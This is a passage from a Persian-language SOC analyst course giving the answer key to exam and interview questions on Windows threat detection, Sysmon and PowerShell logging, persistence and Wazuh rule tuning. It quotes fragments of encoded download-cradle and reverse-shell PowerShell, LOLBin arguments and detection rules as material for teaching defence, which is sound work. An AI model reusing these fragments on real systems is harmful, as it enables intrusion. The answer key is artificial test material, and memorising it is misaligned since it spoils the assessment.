25. ‏SID ‏`...-1143` برای s.rahimi در سؤال 12 فرضی است. مقدار واقعی را با `Get-ADUser s.rahimi` بخوان.
26. همه‌ی اسکریپت‌ها و rule‌ها در محیط نوشتن اجرا نشده‌اند. در این نوبت حتی parse ‏syntax اسکریپت‌ها هم اجرا نشد (اجازه‌ی اجرا نبود).

## پاسخ‌نامه‌ی آزمون

**1. ب.**
‏action ِ یک task را سرویس Task Scheduler اجرا می‌کند، و آن سرویس داخل `svchost.exe -k netsvcs -p -s Schedule` است.
الف غلط است : `schtasks.exe` فقط task را می‌سازد و بعد تمام می‌شود.
ج غلط است : سازنده‌ی task در 4698 است (`ClientProcessId`)، نه در parent ِ اجرا.
د : بعضی task‌ها با COM handler در `taskhostw.exe` اجرا می‌شوند، ولی «همیشه» نیست. action از نوع Exec زیر svchost است.
درس : اگر parent ‏`svchost -s Schedule` دیدی، بپرس «کدام task؟» و برو سراغ 4698 و 200/201.

**2. ب.**
‏`Image` مسیر و نام فعلی را دارد : `C:\Users\Public\upd.exe`.
‏`OriginalFileName` از PE header خوانده می‌شود و `CertUtil.exe` می‌ماند. ‏`Description` هم از همان resource است.
برای همین rule ‏101713 روی `originalFileName` نوشته شده، نه `image`.
‏`CurrentDirectory` و `ParentImage` ربطی به هویت binary ندارند.

**3.** ‏`-EncodedCommand` باید base64 ِ متن **UTF-16LE** باشد. هر کاراکتر ASCII دو بایت است و بایت دوم صفر است.
با UTF-8 آن بایت‌های صفر به‌صورت `\0` یا نقطه دیده می‌شوند.
درست : decode با UTF-16LE، مثلاً `[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b))` روی ماشین تحلیل، یا `L1-07-decode-ps.py` روی SRV-LNX01.
بهتر از هر دو : 4104 همان PID و همان ثانیه، که متن decode‌شده را دارد.
و هرگز سایت آنلاین : داده‌ی مشتری بیرون می‌رود.

**4.**
- ‏`JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAg` یعنی `$c=New-Object ` در UTF-16LE. ‏`JAB` = متن با `$` شروع می‌شود. یک متغیر ساخته می‌شود از یک شیء .NET؛ قدم بعد ببین چه کلاسی : `Net.WebClient`، `Net.Sockets.TCPClient`، ‏`IO.MemoryStream`.
- ‏`SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA` یعنی `IEX (New-Object`. یعنی نتیجه‌ی یک شیء تازه مستقیم اجرا می‌شود : الگوی کلاسیک download cradle.
- هر دو `A`‌های میانی دارند، پس هر دو لایه‌ی `-EncodedCommand` هستند، نه `FromBase64String` داخلی.
این یک «حدس آگاهانه» برای اولویت‌بندی است، نه verdict. ‏verdict از 4104 و رفتار بعدی می‌آید.

**5. ب.**
‏4698 را خود سرویس Task Scheduler می‌نویسد، هر ابزاری که task را ساخته باشد : `schtasks.exe`، `Register-ScheduledTask`، COM از macro، یا WMI.
‏Sysmon 1 برای `schtasks.exe` در این حالت اصلاً وجود ندارد. 7045 مال service است و Sysmon 19 مال WMI filter.
شرط : subcategory ‏Other Object Access Events روشن باشد (baseline ‏BASE-01).

**6.**
‏4104 (script block logging) : متن کدی که engine کامپایل می‌کند، بعد از decode ِ `-EncodedCommand` و بعد از ساخته شدن کد با `Invoke-Expression`.
‏4103 (module logging) : هر cmdlet و function که اجرا شد، با پارامترها و **مقدار bind‌شده‌ی** هر پارامتر در `Payload`، به‌علاوه‌ی `Host Application`.
‏4103 داده‌ی حساس بیشتری دارد : مقدارهای زمان اجرا را دارد، حتی وقتی در متن کد فقط یک متغیر بوده. password ای که از یک فایل خوانده و به `ConvertTo-SecureString -AsPlainText` داده شده، در 4104 فقط `$p` است ولی در 4103 خود مقدار.
برای همین دسترسی به این channel باید محدود باشد و در ticket فقط تکه‌ی لازم بیاید.

**7.**
‏rule ‏101702 ‏(level 12) fire می‌کند : نام `EXCEL.EXE` در مسیری بیرون از `C:\Program Files\Microsoft Office\`.
‏101700 fire نمی‌کند : parent این process ‏`wscript.exe` است، نه Office. خود این «EXCEL» parent ِ چیزی نیست.
خواندن :
- ‏`OriginalFileName: Cmd.Exe` و `Description: Windows Command Processor` : این `cmd.exe` با نام Excel است. masquerading، T1036.005.
- ‏`ParentImage: wscript.exe` : یک فایل `.js` یا `.vbs` اجرا شده. احتمالاً attachment یا دانلود. T1059.005 یا T1059.007.
- ‏`whoami /groups` : discovery، T1033. مهاجم می‌خواهد بداند admin است یا نه.
- مسیر `C:\Users\Public\Documents` : user-writable و مشترک بین کاربرها.
‏verdict اولیه : مشکوک قوی، تقریباً TP. هیچ کار مشروعی `cmd.exe` را به نام Excel در Public کپی نمی‌کند.
قدم بعد : ‏`ParentCommandLine` ِ wscript (کدام فایل اسکریپت)، Sysmon 11 برای ساخت `EXCEL.EXE` در آن مسیر، Sysmon 3 و 22 همان بازه، و scope روی WS01. ‏escalate به Tier 2. severity ‏P2 (اجرای بدافزار روی یک کلاینت).

**8.**

```xml
<rule id="101750" level="12">
  <if_sid>61603, 61618</if_sid>
  <field name="win.eventdata.parentImage" type="pcre2">(?i)\\wmiprvse\.exe$</field>
  <field name="win.eventdata.image" type="pcre2">(?i)\\(powershell|pwsh|cmd)\.exe$</field>
  <description>L1-07: WmiPrvSE.exe started $(win.eventdata.image) on $(win.system.computer): $(win.eventdata.commandLine)</description>
  <mitre>
    <id>T1047</id>
    <id>T1546.003</id>
  </mitre>
</rule>
```

- ‏parent‌ها همان 61603 و 61618 هستند، مثل بقیه‌ی rule‌های Sysmon 1 این فصل.
- ‏`(?i)` چون Sysmon حالت حروف را همان‌طور که سیستم داده می‌نویسد.
- دو `<field>` با نام‌های متفاوت : شرط AND.
- بعد از نصب، یک شبیه‌سازی WMI بزن و با logtest ببین rule داخلی دیگری روی WmiPrvSE جلو نیفتاده. اگر افتاده، ID آن را به `if_sid` اضافه کن.
- چرا 12 و نه 15 : ‏`WmiPrvSE ‏→ PowerShell` منبع مشروع هم دارد : SCCM، ابزار مانیتورینگ، admin ای که با `Invoke-CimMethod Win32_Process Create` از راه دور کار می‌کند. همین الگو هم consumer دائمی (T1546.003) است و هم lateral movement با WMI ‏(T1047). triage لازم است، نه بیدار کردن همه.

**9.**

```text
agent.name:WS01 and data.win.system.eventID:4104 and data.win.eventdata.scriptBlockText:*DownloadString*
```

با time picker روی «Last 24 hours».
دام‌ها (هر کدام کافی است) :
- حروف : field ‏keyword به حروف حساس است. `downloadstring` یا `DOWNLOADSTRING` پیدا نمی‌شود. چند شکل بنویس یا از rule ‏101730 شروع کن که `(?i)` دارد.
- ‏obfuscation : `'Down'+'loadString'` یا `DownloadString` با backtick در متن 4104 همان‌طور که نوشته شده می‌آید. 4104 متن decode‌شده‌ی `-enc` را دارد، ولی تکه‌تکه کردن رشته را باز نمی‌کند.
- ‏level 0 : 4104 عادی rule ای ندارد که آن را به `wazuh-alerts-*` ببرد. اگر archive روشن نیست، این query فقط 4104 هایی را پیدا می‌کند که rule ای مثل 101730 یا 91837 رویشان fire کرده.
- ‏wildcard ابتدای مقدار در indexer بزرگ کند است.

**10. ج.**
‏1122 = audit. ‏1121 = block. ‏1129 = کاربر در حالت Warn از block رد شد. ‏1116 تشخیص بدافزار است و 5007 تغییر تنظیم Defender.

**11.**
- ‏AMSI محتوا را در لحظه‌ی اجرا scan می‌کند. یعنی کد تا مرحله‌ی اجرا رسیده بود. کسی چیزی را اجرا کرده.
- ‏block فقط همان script block یا همان buffer است. هر چه قبل از آن اجرا شده، اجرا شده : script block‌های قبلی، دانلود، ساخت task یا Run key. در T-1070، task و دانلود موفق بودند.
- (اضافه) ‏persistence ای که قبلاً ساخته شده، همان زنجیره را بعداً دوباره اجرا می‌کند؛ اگر امضا یا محتوای سرور عوض شود، بار بعد block نمی‌شود.

**12.**
- یک Run key در HKCU ِ کاربری با SID ‏`...-1143` (در این سؤال s.rahimi فرض شده؛ بخش 10.4) ساخته شده. در logon بعدی او، `explorer.exe` آن را اجرا می‌کند.
- ‏`Image` ‏PowerShell است، نه `reg.exe`. پس Sysmon 1 جدیدی برای «نوشتن» نیست. باید خود همان PowerShell را پیدا کنی.
- مقدار به یک exe در `AppData\Roaming` اشاره می‌کند : مسیر user-writable. rule ‏101720 به‌خاطر `\appdata\` fire می‌کند.
- نام `OneDriveStandaloneUpdate` شبیه OneDrive است. ‏OneDrive واقعی از `AppData\Local\Microsoft\OneDrive\` اجرا می‌شود، نه از `Roaming\Microsoft\Updates`. masquerading با نام.
قدم بعد :
1. ‏PowerShell ِ نویسنده : Sysmon 1 همان `ProcessId` یا `ProcessGuid` قبل از 14:02:55 روی WS02، و parent آن.
2. ‏4104 و 4103 همان دقیقه : چه کد دیگری اجرا شد؟
3. ‏Sysmon 11 برای ساخت `odsu.exe` و `Hashes` آن (lookup طبق L1-06).
4. آیا `odsu.exe` تا الان اجرا شده؟ Sysmon 1 با این `Image`. اگر بله، Sysmon 3 و 22.
5. همان value و hash روی بقیه‌ی host‌ها.
تا وقتی parent و 4104 ثابت نکنند که مشروع است، TP احتمالی و P2.

**13.** هر سه از این‌ها :
- ‏PowerShell 7 : policy زیر `...\Policies\Microsoft\PowerShellCore` و channel ‏`PowerShellCore/Operational` جداست. GPO ‏Windows PowerShell آن را پوشش نمی‌دهد.
- ‏PowerShell 2.0 : روی Windows Server 2022 یا ویندوزهای قدیمی‌تر، `-Version 2` بدون script block logging و AMSI اجرا می‌شود.
- ‏SIEM : event روی host هست ولی به SIEM نمی‌رسد (channel در agent.conf نیست) یا با level 0 index نمی‌شود، یا channel ‏15 MB است و تا روز تحقیق پاک شده.
- ‏host‌هایی که GPO به آن‌ها نرسیده : مثل یافته‌ی A در L1-03، کامپیوتری که در `CN=Computers` مانده.
- ‏Protected Event Logging بدون decrypt در collector : event هست ولی SIEM متن رمزشده را می‌بیند.
- دست‌کاری تنظیم logging داخل حافظه‌ی همان process : به جزئیات نمی‌پردازیم؛ نشانه‌اش سکوت ناگهانی 4104 از یک host فعال است.

**14. ب.** ‏T1218.010 Regsvr32. ‏T1218.011 مال rundll32 است، T1218.005 مال mshta و T1547.001 ‏Run key.

**15.**
- ‏System 7045 : بدون audit policy همیشه هست. `ImagePath` و نوع start را دارد. نام سازنده را ندارد.
- ‏Security 4697 : به subcategory ‏Security System Extension نیاز دارد. `SubjectUserName` و `SubjectLogonId` یعنی **چه کسی**.
- ‏Sysmon 13 روی `HKLM\System\CurrentControlSet\Services\<name>\ImagePath` : ‏`Image` برابر `services.exe` است، نه `sc.exe` یا PowerShell، چون service را SCM می‌نویسد.
سازنده را با Sysmon 1 برای `sc.exe` یا با 4103 برای `New-Service` پیدا کن.

**16. (مصاحبه‌ای، بینش 6.1)**
جواب کوتاه : «هنوز نه. ‏Blocked یعنی یک مرحله متوقف شد، نه این‌که چیزی اجرا نشد.»
قبل از بستن نشان می‌دهم :
- ‏process tree : چه کسی این interpreter را اجرا کرد؟ Office، task، کاربر؟
- ‏4104 قبل از block : چه script block‌هایی قبلاً اجرا شدند؟
- شبکه : Sysmon 3 و 22 و Zeek. چیزی دانلود شد؟
- ‏persistence : 4698، Sysmon 13 روی Run، 7045، Sysmon 20 و 21، همان دقیقه.
- منشأ و scope : فایل از کجا آمد و چه کسان دیگری آن را دارند؟
اگر همه‌ی مرحله‌ها توضیح داده شد و هیچ چیزی موفق نبود، می‌شود با «blocked at stage X, no prior stage succeeded» بست، با evidence.
آنچه مصاحبه‌گر می‌خواهد بشنود : تو «اجرای مرحله‌ای» را می‌فهمی و AV را مرز نهایی نمی‌دانی.

**17. (مصاحبه‌ای، بینش 6.3)**
جواب : «نبودن alert یعنی rule چیزی را ندید، نه این‌که چیزی نبود.»
- ‏`Register-ScheduledTask`، COM از macro، WMI و `New-ScheduledTask` هیچ `schtasks.exe` ای نمی‌سازند. task را سرویس Schedule می‌نویسد.
- اثبات : در lab شبیه‌سازی `ScheduledTaskCim` را اجرا می‌کنم. 4698 و 106 می‌آیند، rule ‏schtasks ساکت می‌ماند. همین یک تست کافی است.
- اصلاح : rule روی 4698 با `TaskContent` (101725 و 101726)، و Sysmon 11 در `C:\Windows\System32\Tasks\` به‌عنوان پشتیبان.
- عقب‌نگری : hunt روی 4698 هشت ماه گذشته در SIEM (اگر retention اجازه بدهد)، و inventory فعلی task‌ها روی همه‌ی host‌ها با Autoruns یا `Get-ScheduledTask`، مقایسه با baseline.
درس : detection را روی اثر بنویس، نه روی ابزار.

**18. (مصاحبه‌ای، بینش 6.5 و 6.6)** به ترتیب :
1. همان لحظه heads-up به Tier 2 با ساعت اجرای task. 12 دقیقه برای کامل کردن triage کافی نیست.
2. ‏`Export-ScheduledTask` به پوشه‌ی case و hash آن. XML ‏evidence است.
3. ‏`Disable-ScheduledTask` قبل از زمان اجرا. حذف نه.
4. بعد از زمان اجرا تأیید : هیچ TaskScheduler 200 یا 201 و هیچ child ِ `svchost -s Schedule` با آن command.
5. ‏isolate با حفظ agent (`L1-07-Set-HostIsolation.ps1` یا EDR)، با تأیید Tier 2.
6. ‏restart نه : حافظه، process‌های زنده و اتصال‌ها از بین می‌روند، و یک restart خودش trigger ِ persistence‌های دیگر است : task با `AtStartup` یا `AtLogon`، Run key، service ‏auto start.
7. حذف task و فایل‌ها بعد از جمع‌آوری evidence و با تصمیم Tier 2.
درس : ‏containment یعنی متوقف کردن، نه پاک کردن؛ و StartBoundary یک deadline است.

**19. (سناریو)**
‏(الف) قبل از BTP، هر کدام با evidence :
- ‏`ParentCommandLine` دقیقاً همان فایل ماه‌های قبل است؟ همان مسیر روی share، نه یک کپی در Downloads یا Temp.
- ‏`CommandLine` ِ child دقیقاً همان است؟ مقایسه با ticket‌های 1 نوامبر و 1 دسامبر، کاراکتر به کاراکتر. فقط پارامتر ماه باید عوض شده باشد (`202612`).
- زمان با الگو جور است؟ 4 ژانویه 2027 دوشنبه است، اولین روز کاری ماه بعد از تعطیلات. جور است.
- ‏`export_gl.bat` چه کرد؟ child‌های cmd.exe (Sysmon 1 با ParentProcessGuid آن) و Sysmon 3. فقط همان چیزهای همیشگی؟
- ‏`MonthEnd_Close.xlsm` و `export_gl.bat` اخیراً عوض شده‌اند؟ تاریخ تغییر و چه کسی (4663 روی share اگر auditing هست، یا از مالک فایل بپرس). مهاجمی که یک فایل مالی قابل‌اعتماد را عوض کند، از همین استثنا رد می‌شود.
- مالک فرایند در مالی آن را تأیید می‌کند، کتبی.
‏(ب) استثنا، child ِ 101700، باریک و با تاریخ بازبینی :

```xml
<!-- Exception CHG-2027-001, owner: finance lead, approved 2027-01-04, review 2027-04-01 -->
<rule id="101751" level="3">
  <if_sid>101700</if_sid>
  <field name="win.eventdata.parentCommandLine" type="pcre2">(?i)\\\\DC01\\Finance\$\\Close\\MonthEnd_Close\.xlsm"?\s*$</field>
  <field name="win.eventdata.commandLine" type="pcre2">(?i)^C:\\Windows\\system32\\cmd\.exe /c ""\\\\DC01\\Finance\$\\Close\\export_gl\.bat" \d{6}"$</field>
  <description>L1-07 exception CHG-2027-001: month-end GL export from the finance workbook on $(win.system.computer)</description>
</rule>
```

- ‏level 3، نه 0 : رکورد می‌ماند و اگر روزی ساعت یا تعداد عوض شد، دیده می‌شود.
- ‏101701 قبل از این rule در فایل است. اگر روزی همین parent یک PowerShell رمزشده بسازد، 101701 با level 14 می‌آید و این استثنا کمکی به مهاجم نمی‌کند.
- کنار استثنا : حق نوشتن روی `\\DC01\Finance$\Close\` فقط برای دو نفر، و FIM یا auditing روی آن دو فایل. استثنا روی یک فایل یعنی آن فایل حالا یک دارایی امنیتی است.
- اگر روزی ASR در Block رفت، همین فرایند شکسته می‌شود. استثنای ASR با مسیر فایل است، نه با command line؛ این را از حالا در برنامه‌ی ASR بنویس.
‏(ج) هرگز : استثنا با «parent ‏EXCEL.EXE و child ‏cmd.exe»، با نام کاربر به‌تنهایی، با wildcard روی هر `.bat` در share، روی کل host، یا هر چیزی که PowerShell رمزشده یا مخفی را هم بپوشاند.

**20. (سناریو)**
به ترتیب :
1. ‏decode ِ `Destination` با decoder محلی : `$s=New-Object Net.Sockets.TCPClient...`. یک TCP client خام در یک consumer مخفی با SYSTEM. هیچ ابزار مدیریتی این شکل را ندارد. ‏`WinSATHealth` نامی شبیه یک جزء ویندوز است (T1036.004).
2. ‏Sysmon 19 همان ثانیه : filter کی fire می‌کند؟ اگر «هر چند ثانیه» است، ممکن است همین الان اجرا شده باشد.
3. اجرا شده؟ Sysmon 1 روی WS02 با `ParentImage` ‏`WmiPrvSE.exe` و `powershell.exe -nop -w hidden -enc ...` بعد از 02:14:09. اگر بله، Sysmon 3 به کجا، و همان IP در Zeek.
4. ‏it.admin از کجا آمد؟ ‏4624 روی WS02 حدود 02:14 با `TargetUserName` ‏it.admin : ‏`LogonType` و `IpAddress`. ‏logon نوع 3 از 10.10.10.21 یعنی ساخت از راه دور با WMI از WS01 (T1047، T1021).
5. ‏DC01 : 4768 و 4769 برای it.admin در همان بازه و IP مبدأ. 4625 های قبلی؟
6. ‏WS01 و هر host دیگری که it.admin روی آن admin است : همان Sysmon 20 و 21، همان logon.
7. ‏escalation فوری با تلفن، قبل از تمام شدن همه‌ی قدم‌ها.
‏severity : ‏P1. یک حساب privileged ‏(admin محلی همه‌ی workstation‌ها، از گروه WS-LocalAdmins) ساعت 2 بامداد بدون change ticket یک persistence مخرب با SYSTEM ساخته. این «نفوذ تأییدشده روی حساب privileged» در ماتریس L1-01 است.
چرا فقط WS02 نیست : persistence روی WS02 نتیجه است، نه منشأ. کسی credential ِ it.admin را دارد و از جایی وصل شده. همان credential روی همه‌ی workstation‌ها کار می‌کند. scope یعنی همه‌ی host‌هایی که it.admin به آن‌ها دسترسی دارد، و host مبدأ logon.
‏containment پیشنهادی برای Tier 2 : غیرفعال کردن یا reset ِ it.admin با هماهنگی (مراقب باش مهاجم را زودتر از scope کامل خبردار نکنی؛ تصمیم Tier 2 و incident lead است)، isolate ِ WS02 و host مبدأ، حذف subscription فقط بعد از export (`Get-CimInstance -Namespace root\subscription` برای هر سه کلاس).

## پاسخ‌نامه‌ی مصاحبه

### 1. ‏[L1] LOLBin

پاسخ نمونه :
- ‏binary امضاشده و داخلی ویندوز که مهاجم برای اجرا، دانلود یا decode از آن استفاده می‌کند : rundll32، regsvr32، mshta، certutil.
- چرا : از قبل روی سیستم هست، امضای Microsoft دارد، و در log شبیه کار admin است.
- تشخیص روی نام نه، روی سه چیز : آرگومان (`javascript:`، `/i:`، `-urlcache`، URL)، مسیر چیزی که load می‌کند (Temp، AppData، Public)، و رابطه (parent ‏Office، child ‏shell، اتصال شبکه).
- همیشه `OriginalFileName` کنار `Image`، چون rename ارزان است.
- مرجع : LOLBAS و ATT&CK ‏T1218.
مصاحبه‌گر واقعاً چه می‌سنجد : این‌که فرق «binary مشکوک» و «استفاده‌ی مشکوک» را می‌فهمی و به هزینه‌ی صف فکر می‌کنی.
پاسخ ضعیف : «rundll32 و certutil را alert می‌کنیم.» چرا ضعیف : صف را با هزاران اجرای عادی پر می‌کند و rename آن را دور می‌زند.
سؤال بعدی محتمل : «یک LOLBin را بگو که در کار عادی تقریباً هیچ‌وقت نمی‌بینی.» جواب کوتاه : `regsvr32` با `scrobj.dll` و `/i:`، یا `mshta` با `vbscript:` روی یک کلاینت امروزی.

### 2. ‏[L1] «Word یک PowerShell ساخت»

پاسخ نمونه :
- ‏event خام Sysmon 1 را باز می‌کنم، نه عنوان alert.
- ‏`ParentImage` زیر `Program Files\Microsoft Office` است؟ اگر نه، masquerade.
- ‏`ParentCommandLine` : کدام سند؟ از کجا آمد (Outlook، مرورگر، archive)؟
- ‏CommandLine ‏PowerShell : encoded، hidden، URL؟ متن واقعی را از 4104 همان PID می‌خوانم.
- بعدش : Sysmon 3 و 22، child process، Sysmon 11.
- ‏persistence : 4698، Sysmon 13 روی Run، 7045، Sysmon 20 و 21.
- ‏scope : همان email یا فایل برای چه کسانی رفت.
- ‏verdict، severity (معمولاً P2)، escalation؛ اگر persistence به‌زودی اجرا می‌شود، همان لحظه خبر می‌دهم.
مصاحبه‌گر واقعاً چه می‌سنجد : ترتیب فکر. از process به parent، از parent به منشأ، و از process به بعدش.
پاسخ ضعیف : «base64 را decode می‌کنم و اگر بد بود، host را isolate می‌کنم.» چرا ضعیف : نه منشأ، نه persistence، نه scope؛ و containment بدون تأیید.
سؤال بعدی محتمل : «اگر Defender همان لحظه چیزی را block کرده باشد چه؟» جواب کوتاه : ‏block یک مرحله است. هر مرحله را جدا «موفق یا block» می‌کنم (بخش 4، گام 6).

### 3. ‏[L1] script block logging

پاسخ نمونه :
- ‏PowerShell متن هر script block را که کامپایل می‌کند، در event ‏4104 در `Microsoft-Windows-PowerShell/Operational` ثبت می‌کند. برای PowerShell 7 در `PowerShellCore/Operational`.
- متن بعد از decode ِ `-EncodedCommand` و بعد از ساخت کد با `Invoke-Expression` است. یعنی obfuscation لایه‌ی بیرونی را دور می‌زند.
- اسکریپت بزرگ چند تکه است؛ با `ScriptBlockId` و `MessageNumber` به هم می‌چسبند.
- با GPO یا policy ‏`EnableScriptBlockLogging` روشن می‌شود.
- داده‌ی حساس دارد : دسترسی محدود، و در ticket فقط تکه‌ی لازم.
مصاحبه‌گر واقعاً چه می‌سنجد : این‌که می‌دانی جواب triage ِ encoded PowerShell در کجاست.
پاسخ ضعیف : «همه‌ی command‌های PowerShell را log می‌کند.» چرا ضعیف : متن کد است، نه مقدار پارامترها (آن 4103 است)؛ و PowerShell 7 و 2.0 را جا انداخته.
سؤال بعدی محتمل : «فرقش با transcription چیست؟» جواب کوتاه : transcript ورودی و خروجی session را در فایل متنی می‌نویسد، شبیه ضبط صفحه؛ 4104 کد را در event log، که به SIEM می‌رود.

### 4. ‏[L1] AMSI (جواب بدیهی ناقص است)

پاسخ نمونه :
- یک interface است، نه یک آنتی‌ویروس. برنامه‌هایی مثل PowerShell، WSH و macro ‏VBA محتوا را **بعد از de-obfuscation** و قبل از اجرا به AV نصب‌شده می‌دهند.
- اثرش به provider بستگی دارد. بدون AV ‏AMSI‌سازگار، کاری نمی‌کند.
- خودش event log نمی‌نویسد. telemetry آن تشخیص Defender است : 1116 با `Detection Source: AMSI`.
- داخل همان process اجرا می‌شود، پس مهاجم داخل همان process می‌تواند آن را دست‌کاری کند. برای همین تلاش برای bypass خودش یک سیگنال است (4104، T1685).
- تست امن : رشته‌ی رسمی AMSI Test Sample.
مصاحبه‌گر واقعاً چه می‌سنجد : این‌که AMSI را یک «دید» می‌دانی با محدودیت، نه یک دیوار.
پاسخ ضعیف : «AMSI جلوی اسکریپت‌های مخرب را می‌گیرد.» چرا ضعیف : نه وابستگی به provider را می‌گوید، نه in-process بودن، نه این‌که detection یعنی «کد به اجرا رسید».
سؤال بعدی محتمل : «اگر AMSI bypass موفق شود، چه چیزی هنوز می‌بینی؟» جواب کوتاه : ‏4104، چون script block logging مستقل از AMSI است؛ و رفتار بعدی در Sysmon و شبکه.

### 5. ‏[L2] چهار persistence و telemetry آن

پاسخ نمونه :
- ‏Run key ‏(T1547.001) : Sysmon 13 روی `...\CurrentVersion\Run`. اجرا با parent ‏explorer در logon.
- ‏service ‏(T1543.003) : 7045، 4697 (چه کسی)، Sysmon 13 روی `ImagePath` با Image ‏`services.exe`.
- ‏scheduled task ‏(T1053.005) : 4698 با `TaskContent`، TaskScheduler 106 و 200/201، Sysmon 11 در `System32\Tasks`. بدون `schtasks.exe` هم ساخته می‌شود.
- ‏WMI subscription ‏(T1546.003) : Sysmon 19، 20، 21 و WMI-Activity 5861. اجرا با parent ‏WmiPrvSE و SYSTEM.
- ‏hunt : diff با baseline، Autoruns، و تمرکز روی interpreter، مسیر user-writable و `-enc` در داده‌ی persistence.
مصاحبه‌گر واقعاً چه می‌سنجد : این‌که برای هر روش منبع درست را می‌شناسی و دام «سازنده‌ی ظاهری» را می‌دانی.
پاسخ ضعیف : «با Autoruns همه را پیدا می‌کنم.» چرا ضعیف : Autoruns حالت فعلی است، نه زمان، سازنده و زنجیره؛ و روی صدها host در لحظه‌ی alert کار نمی‌کند.
سؤال بعدی محتمل : «کدام از این چهار بدون admin ممکن است؟» جواب کوتاه : ‏Run key در HKCU و task در سطح کاربر. service و WMI دائمی admin می‌خواهند.

### 6. ‏[L2] ‏parent ‏explorer یعنی کاربر؟ (جواب بدیهی غلط است)

پاسخ نمونه :
- نه لزوماً. ‏explorer در logon همه‌ی Run key‌ها و پوشه‌ی Startup را اجرا می‌کند. چیزی که چند ثانیه بعد از logon با parent ‏explorer آمده، احتمالاً persistence است.
- ‏ShellExecute از برنامه‌های دیگر هم گاهی به explorer نسبت داده می‌شود.
- ‏parent PID spoofing : یک process می‌تواند هنگام ساختن child، parent دیگری معرفی کند. Sysmon و 4688 همان را می‌نویسند.
- چک : زمان نسبت به 4624 ِ همان `LogonId`، Sysmon 13 روی Run که همین command را دارد، و منطق : آیا کاربر واقعاً این را باز می‌کند؟
مصاحبه‌گر واقعاً چه می‌سنجد : این‌که به یک field بیش از اندازه اعتماد نمی‌کنی.
پاسخ ضعیف : «بله، explorer یعنی double-click کاربر.» چرا ضعیف : یک Run key مخرب را «کار کاربر» می‌خواند و می‌بندد.
سؤال بعدی محتمل : «spoofing را با Sysmon چطور تشخیص می‌دهی؟» جواب کوتاه : مطمئن نه؛ به telemetry سطح kernel ‏EDR نیاز است. با Sysmon فقط ناسازگاری منطقی را می‌بینی.

### 7. ‏[L2] ‏SCCM و `-EncodedCommand`

پاسخ نمونه :
- ‏rule را خاموش نمی‌کنم و level کل rule را پایین نمی‌آورم.
- چند روز داده را دسته‌بندی می‌کنم : کدام `ParentImage`، کدام کاربر (معمولاً SYSTEM)، کدام مسیر و چه الگویی در متن decode‌شده.
- استثنا روی ترکیب دقیق : parent مشخص در مسیر مشخص (مثلاً agent ‏SCCM) **و** کاربر SYSTEM، با تاریخ بازبینی و مالک.
- استثنا نباید parent‌های Office، مرورگر یا کاربر تعاملی را بپوشاند.
- یک rule ‏4104 روی محتوا (download و اجرا، AMSI tampering) استثنا نمی‌گیرد. اگر مهاجم از خود SCCM سوءاستفاده کند، محتوا او را لو می‌دهد.
مصاحبه‌گر واقعاً چه می‌سنجد : tuning ‏بدون ساختن در پشتی.
پاسخ ضعیف : «parent ‏ccmexec را exclude می‌کنم.» چرا ضعیف : کل SCCM را کور می‌کند؛ مهاجمی که به console ‏SCCM برسد دقیقاً از همین راه اسکریپت پخش می‌کند.
سؤال بعدی محتمل : «از کجا می‌فهمی یک استثنا زیادی پهن است؟» جواب کوتاه : با یک شبیه‌سازی مخرب از همان parent در lab تست می‌کنم. اگر alert نیامد، پهن است.

### 8. ‏[L2] ‏EDR در برابر Sysmon و SIEM

پاسخ نمونه :
- ‏EDR : sensor در سطح kernel، دید به تغییر حافظه و injection، AMSI کامل، detection رفتاری آماده، و response : isolate با یک کلیک، kill، quarantine، live response.
- ‏Sysmon و SIEM : telemetry خوب و قابل کنترل، rule باز و شفاف، هزینه‌ی license کم، ولی response ندارد و دید به حافظه محدود است، و Sysmon را admin متوقف می‌کند.
- برای مشتری کوچک : اگر بودجه هست، یک EDR مدیریت‌شده برای جلوگیری و response، به‌علاوه‌ی SIEM برای log‌های دیگر (AD، firewall، Exchange). اگر نیست : Defender با ASR و Tamper Protection، Sysmon و Wazuh، و یک runbook ‏isolate دستی.
- مهم‌تر از ابزار : چه کسی alert را می‌بیند و چقدر سریع.
مصاحبه‌گر واقعاً چه می‌سنجد : این‌که ابزار را با نیاز و بودجه می‌سنجی، نه با برند.
پاسخ ضعیف : «EDR همیشه بهتر است.» چرا ضعیف : بدون کسی که alert را ببیند، EDR فقط یک license گران است؛ و log‌های غیر endpoint را پوشش نمی‌دهد.
سؤال بعدی محتمل : «EDR را چطور کور می‌کنند؟» جواب کوتاه : با admin یا driver آسیب‌پذیر (BYOVD) callback‌ها را حذف یا service را متوقف می‌کنند. سکوت ناگهانی یک host خودش alert است.

### 9. ‏[L2] اثبات PowerShell logging

پاسخ نمونه :
- ‏policy نشان نمی‌دهد که event تولید و به SIEM رسید.
- روی یک host نمونه از هر نوع (کلاینت، سرور، DC) یک marker اجرا می‌کنم : `powershell -NoProfile -Command "Write-Output <marker>"` و همین با `pwsh`.
- روی host : 4104 و 4103 با marker. در SIEM : همان event در کمتر از چند دقیقه.
- ‏`powershell -Version 2` روی سرورها : اگر engine 2.0 بالا آمد (400 با `EngineVersion=2.0`)، نقطه‌ی کور هست.
- اندازه‌ی channel و retention در SIEM.
- نتیجه را در یک جدول با host، تاریخ و evidence به مشتری می‌دهم. این تست را دوره‌ای تکرار می‌کنم، مثل canary ‏L1-03.
مصاحبه‌گر واقعاً چه می‌سنجد : «ثابت کن» در برابر «فرض کن».
پاسخ ضعیف : «gpresult نشان می‌دهد GPO اعمال شده.» چرا ضعیف : GPO می‌گوید تنظیم هست، نه این‌که event به SIEM رسید یا PowerShell 7 پوشش داده شد.
سؤال بعدی محتمل : «اگر روی یک host، 4104 هست ولی در SIEM نیست؟» جواب کوتاه : ‏hop بعدی : agent.conf و channel، بعد decoder و rule level (L1-02 بخش 3.9).

### 10. ‏[L2] شبیه‌سازی‌ای که انتظارت را غلط درآورد (تجربه، از lab)

پاسخ نمونه (از بخش 3 همین فصل؛ با داده‌ی lab خودت بازنویسی کن) :
- «فکر می‌کردم هر task یک `schtasks.exe` در Sysmon 1 دارد. در lab با `Register-ScheduledTask` یک task ساختم و Sysmon 1 هیچ چیزی نداشت؛ فقط 4698، TaskScheduler 106، Sysmon 11 از `svchost.exe` و 4103.»
- «نتیجه : rule ‏persistence را به 4698 بردم و با همان شبیه‌سازی ثابت کردم که rule جدید fire می‌کند.»
- مورد دوم ممکن : Sysmon 13 ِ service که `Image` آن `services.exe` بود، نه `sc.exe`.
